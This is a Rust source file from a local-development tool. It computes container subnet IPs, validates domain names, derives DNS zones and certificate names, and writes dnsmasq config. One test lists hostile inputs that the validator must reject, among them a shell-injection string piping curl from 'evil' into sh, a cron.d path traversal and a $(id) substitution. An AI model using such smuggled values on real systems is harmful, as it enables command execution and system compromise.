//! Subnet maths for the pinned container IPs, and turning domains.json into DNS zones.
use std::collections::{BTreeMap, BTreeSet};
use anyhow::{Context, Result, bail};
use std::net::Ipv4Addr;

pub struct Subnet {
    pub cidr: String,
    pub traefik_ip: Ipv4Addr,
    /// first usable address: the host side of the bridge, reachable from containers on EVERY docker network
    pub gateway: Ipv4Addr,
}

/// Picks an address at the top of the subnet. Docker hands out dynamic addresses from the
/// bottom, so the pinned one never collides with other containers.
pub fn pick_ips(cidr: &str) -> Result<Subnet> {
    let (ip, prefix) = cidr.split_once('/').context("subnet must look like 172.30.0.0/24")?;
    let ip: Ipv4Addr = ip.parse().context("invalid subnet address")?;
    let prefix: u32 = prefix.parse().context("invalid subnet prefix")?;
    if !(8..=28).contains(&prefix) {
        bail!("subnet prefix /{prefix} is not supported (use /8 to /28)");
    }
    let mask = u32::MAX << (32 - prefix);
    let broadcast = (u32::from(ip) & mask) | !mask;
    Ok(Subnet {
        cidr: cidr.to_string(),
        traefik_ip: Ipv4Addr::from(broadcast - 3),
        gateway: Ipv4Addr::from((u32::from(ip) & mask) + 1),
    })
}

/// domains.json: `{"domains": ["a.test", "*.dev.x.nl"]}` (a bare top-level array works too).
pub fn parse_domains_json(text: &str) -> Result<Vec<String>> {
    check_all(parse_domains_json_lenient(text)?)
}

/// Every name must be a plain hostname: the names end up in root-owned files and elevated scripts.
pub fn check_all(list: Vec<String>) -> Result<Vec<String>> {
    for d in &list {
        if let Some(why) = validate_domain(d) {
            bail!("invalid name `{}`: {why}", d.chars().take(80).collect::<String>());
        }
    }
    Ok(list)
}

/// Like `parse_domains_json` but without validating the names (the GUI shows and fixes bad ones).
pub fn parse_domains_json_lenient(text: &str) -> Result<Vec<String>> {
    let v: serde_json::Value = serde_json::from_str(text).context("invalid JSON")?;
    let list = v.get("domains").unwrap_or(&v).as_array().context("expected {\"domains\": [...]}")?;
    let names: Vec<String> = list
        .iter()
        .map(|d| Ok(d.as_str().context("domains must be strings")?.trim().to_lowercase()))
        .filter(|d: &Result<String>| d.as_ref().map(|s| !s.is_empty()).unwrap_or(true))
        .collect::<Result<_>>()?;
    Ok(names)
}

/// Legacy domains.txt: one name per line, `#` comments.
pub fn parse_domains_txt(text: &str) -> Result<Vec<String>> {
    check_all(
        text.lines()
            .map(|l| l.trim())
            .filter(|l| !l.is_empty() && !l.starts_with('#'))
            .map(|l| l.to_lowercase())
            .collect(),
    )
}

/// Endings that are reserved for private use: no public site lives there, so the whole ending can be local.
/// (`.localhost` needs no DNS, `.local` belongs to mDNS, and `.dev`, `.app` and the like are real public ones.)
const PRIVATE_SUFFIXES: &[&str] = &["test", "internal", "localdomain", "home.arpa"];

fn private_suffix(d: &str) -> Option<&'static str> {
    let host = d.strip_prefix("*.").unwrap_or(d);
    PRIVATE_SUFFIXES.iter().copied().find(|s| host == *s || host.ends_with(&format!(".{s}")))
}

/// A name with a private ending makes that whole ending a zone (`app.test` -> `test`). Otherwise wildcard entries become zones (`*.dev.example.nl` -> `dev.example.nl`). Plain hosts become
/// their own zone unless a wildcard already covers them. `localhost` is left to the OS.
pub fn zones(domains: &[String]) -> Vec<String> {
    let mut wild: Vec<&str> = domains.iter().filter_map(|d| d.strip_prefix("*.")).collect();
    wild.extend(domains.iter().filter_map(|d| private_suffix(d)));
    // a zone inside another zone adds nothing (`myapp.test` is part of `test`)
    let all = wild.clone();
    wild.retain(|w| !all.iter().any(|o| w.ends_with(&format!(".{o}"))));
    let mut out: Vec<String> = wild.iter().map(|s| s.to_string()).collect();
    for d in domains.iter().filter(|d| !d.starts_with("*.")) {
        let covered = wild.iter().any(|w| d == w || d.ends_with(&format!(".{w}")));
        if !covered {
            out.push(d.clone());
        }
    }
    out.retain(|z| z != "localhost" && !z.ends_with(".localhost"));
    out.sort();
    out.dedup();
    out
}

/// How many different subdomains each name has among the listed names (`a.b.test` counts `a` under `b.test`).
fn children(domains: &[String]) -> BTreeMap<&str, BTreeSet<&str>> {
    let mut out: BTreeMap<&str, BTreeSet<&str>> = BTreeMap::new();
    for d in domains {
        let mut rest = d.strip_prefix("*.").unwrap_or(d);
        while let Some((label, parent)) = rest.split_once('.') {
            out.entry(parent).or_default().insert(label);
            rest = parent;
        }
    }
    out
}

/// `*.test`, `*.nl`: a wildcard directly under an ending.
pub fn wildcard_under_ending(d: &str) -> bool {
    d.strip_prefix("*.").is_some_and(|h| !h.contains('.'))
}

/// What the certificate covers: the listed names, plus `*.name` for every name with at least two different
/// subdomains. Browsers refuse a wildcard directly under an ending (`*.test`).
pub fn cert_names(domains: &[String]) -> Vec<String> {
    // a listed `*.test` is for DNS only: no browser accepts it in a certificate
    let mut v: Vec<String> = domains.iter().filter(|d| !wildcard_under_ending(d)).cloned().collect();
    for (parent, c) in children(domains) {
        let w = format!("*.{parent}");
        if c.len() > 1 && parent.contains('.') && parent != "home.arpa" && validate_domain(&w).is_none() && !v.contains(&w) {
            v.push(w);
        }
    }
    v
}

/// The `*.name` zones worth showing: listed wildcards, and names with at least two different subdomains.
/// The flag says whether the certificate covers it too; if not it is DNS only (`*.test`).
pub fn shown_zones(domains: &[String]) -> Vec<(String, bool)> {
    let (zones, certs) = (zones(domains), cert_names(domains));
    let listed = domains.iter().filter_map(|d| d.strip_prefix("*."));
    let mut out: Vec<(String, bool)> = children(domains)
        .into_iter()
        .filter(|(_, c)| c.len() > 1)
        .map(|(p, _)| p)
        .chain(listed)
        .filter_map(|p| {
            let w = format!("*.{p}");
            let certified = p.contains('.') && certs.contains(&w);
            (certified || zones.iter().any(|z| z == p)).then_some((w, certified))
        })
        .collect();
    out.sort_by_key(|(w, certified)| (*certified, sort_key(w)));
    out.dedup();
    out
}

/// The hostnames in a Traefik router rule (`Host(`a.test`) || Host(`b.test`, `c.test`)`) that are safe to take over
/// automatically: private endings and `.localhost`. A public name is only routed here when someone lists it.
pub fn private_hosts(rule: &str) -> Vec<String> {
    rule.split("Host(")
        .skip(1)
        .filter_map(|s| s.split(')').next())
        .flat_map(|args| args.split('`').skip(1).step_by(2))
        .map(|h| h.to_ascii_lowercase())
        .filter(|h| validate_domain(h).is_none() && (private_suffix(h).is_some() || h.ends_with(".localhost")))
        .collect()
}

fn host_labels(d: &str) -> Vec<&str> {
    d.strip_prefix("*.").unwrap_or(d).split('.').collect()
}

/// Top-level domain of a name (`*.dev.shop.dk` -> `dk`).
pub fn tld(d: &str) -> String {
    host_labels(d).last().copied().unwrap_or("").to_string()
}

/// The site a name belongs to: its last two labels (`dev-www.example.nl` -> `example.nl`).
pub fn site(d: &str) -> String {
    let l = host_labels(d);
    if l.len() >= 2 { format!("{}.{}", l[l.len() - 2], l[l.len() - 1]) } else { l.join(".") }
}

/// Sort order for the domain list: TLD, then site, then name (`*.x.nl` sorts as `x.nl`, just before an exact `x.nl`).
pub fn sort_key(d: &str) -> (String, String, String, bool) {
    (tld(d), site(d), host_labels(d).join("."), !d.starts_with("*."))
}

/// Returns a reason when `d` is not a usable hostname / wildcard for the certificate and DNS.
pub fn validate_domain(d: &str) -> Option<&'static str> {
    let host = d.strip_prefix("*.").unwrap_or(d);
    if d.is_empty() {
        return Some("empty");
    }
    if host.contains('*') {
        return Some("`*` is only allowed as the first label (*.example.test)");
    }
    if d.len() > 253 || host.split('.').any(|l| l.len() > 63) {
        return Some("too long (253 characters in total, 63 per label)");
    }
    if !d.starts_with("*.") && !host.contains('.') {
        return Some("needs at least one dot (use a name like app.test)");
    }
    if host.split('.').any(|l| l.is_empty() || l.starts_with('-') || l.ends_with('-')) {
        return Some("empty label or label starting/ending with `-`");
    }
    if !host.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '.') {
        return Some("only letters, digits, `-` and `.` are allowed");
    }
    None
}

pub fn dnsmasq_conf(zones: &[String], answer: &str, header: &str) -> String {
    let mut s = format!("# {header}\n# Generated by local-development from domains.json\n\n");
    for z in zones {
        s.push_str(&format!("address=/{z}/{answer}\n"));
    }
    // `local=` keeps these names out of the upstream lookup: without it only the IPv4 (A) question is answered
    // here, and the AAAA question leaks to the real public records, which IPv6-preferring clients then use.
    s.push('\n');
    for z in zones {
        s.push_str(&format!("local=/{z}/\n"));
    }
    s.push_str(
        "\nserver=1.1.1.1\nserver=8.8.4.4\nstrict-order\nno-resolv\ncache-size=1000\n\
         domain-needed\nbogus-priv\nlisten-address=0.0.0.0\nbind-interfaces\n",
    );
    s
}

#[cfg(test)]
mod tests {
    #[test]
    fn zones_are_shown_only_with_several_subdomains() {
        let d: Vec<String> = ["a.test", "vite.a.test", "v4.a.test", "x.v4.a.test", "solo.test", "one.solo.test"].map(String::from).to_vec();
        assert_eq!(super::shown_zones(&d), vec![("*.test".to_string(), false), ("*.a.test".to_string(), true)]);
    }

    use super::*;

    #[test]
    fn ips_sit_at_top_of_subnet() {
        let s = pick_ips("172.18.0.0/16").unwrap();
        assert_eq!(s.traefik_ip.to_string(), "172.18.255.252");
        let s = pick_ips("172.30.0.0/24").unwrap();
        assert_eq!(s.traefik_ip.to_string(), "172.30.0.252");
    }

    #[test]
    fn json_formats() {
        assert_eq!(parse_domains_json(r#"{"domains":["A.test"," *.b.nl "]}"#).unwrap(), vec!["a.test", "*.b.nl"]);
        assert_eq!(parse_domains_json(r#"["x.test"]"#).unwrap(), vec!["x.test"]);
        assert!(parse_domains_json(r#"{"domains":[1]}"#).is_err());
    }

    #[test]
    fn tld_site_and_sort_order() {
        assert_eq!(tld("*.dev.shop.dk"), "dk");
        assert_eq!(site("dev-www.example.nl"), "example.nl");
        assert_eq!(site("traefik.localhost"), "traefik.localhost");
        let mut v = vec!["dev-b.example.nl", "dev-www.shop.dk", "*.dev.example.nl", "dev-a.example.nl", "x.another.nl"];
        v.sort_by_key(|d| sort_key(d));
        assert_eq!(v, vec!["dev-www.shop.dk", "x.another.nl", "dev-a.example.nl", "dev-b.example.nl", "*.dev.example.nl"]);
    }

    #[test]
    fn dnsmasq_keeps_dev_names_local() {
        let conf = dnsmasq_conf(&["dev-www.example.nl".to_string()], "127.0.0.1", "x");
        assert!(conf.contains("address=/dev-www.example.nl/127.0.0.1"));
        assert!(conf.contains("local=/dev-www.example.nl/"), "AAAA must not leak to the public records");
    }

    #[test]
    fn hostile_names_are_rejected() {
        for bad in ["x';curl evil|sh;'.nl", "../../etc/cron.d/x.nl", "a.nl\nDNS=1.2.3.4", "x.test 1.2.3.4 github.com", "a b.nl", "x$(id).nl"] {
            assert!(parse_domains_json(&format!("{{\"domains\":[{}]}}", serde_json::to_string(bad).unwrap())).is_err(), "{bad}");
        }
        assert!(parse_domains_txt("ok.nl\nbad name.nl\n").is_err());
        assert!(validate_domain(&format!("{}.nl", "a".repeat(64))).is_some());
    }

    #[test]
    fn validation() {
        assert!(validate_domain("*.dev.example.nl").is_none());
        assert!(validate_domain("app.test").is_none());
        assert!(validate_domain("localhost").is_some());
        assert!(validate_domain("a b.test").is_some());
        assert!(validate_domain("a.*.test").is_some());
        assert!(validate_domain("*.").is_some());
    }

    #[test]
    fn private_endings_become_one_zone() {
        let d = parse_domains_txt("app.test\nv4.myapp.test\n*.myapp.test\nbox.home.arpa\ndev.example.nl\napi.dev.example.nl\nx.localhost\n").unwrap();
        // public names stay as narrow as they were listed: `.nl` as a whole is never taken over
        assert_eq!(zones(&d), vec!["api.dev.example.nl", "dev.example.nl", "home.arpa", "test"]);
    }

    #[test]
    fn certificate_wildcards_only_for_several_subdomains() {
        let d: Vec<String> = ["myapp.test", "vite.myapp.test", "files.v4.myapp.test", "solo.test", "*.test"].map(String::from).to_vec();
        let mut expected = d[..4].to_vec();
        expected.push("*.myapp.test".to_string()); // `vite` and `v4`; nothing for `*.test` or single names
        assert_eq!(cert_names(&d), expected);
    }

    #[test]
    fn hosts_from_router_rules() {
        let rule = "Host(`A.test`) || Host(`b.localhost`, `shop.example.nl`) && PathPrefix(`/api`) || HostRegexp(`.+`)";
        assert_eq!(private_hosts(rule), vec!["a.test", "b.localhost"]);
    }

    #[test]
    fn zones_from_domains() {
        let d = parse_domains_txt("# c\ntraefik.test\n*.test\n*.localhost\n*.dev.a.nl\nfoo.other.dev\n").unwrap();
        assert_eq!(zones(&d), vec!["dev.a.nl", "foo.other.dev", "test"]);
    }
}
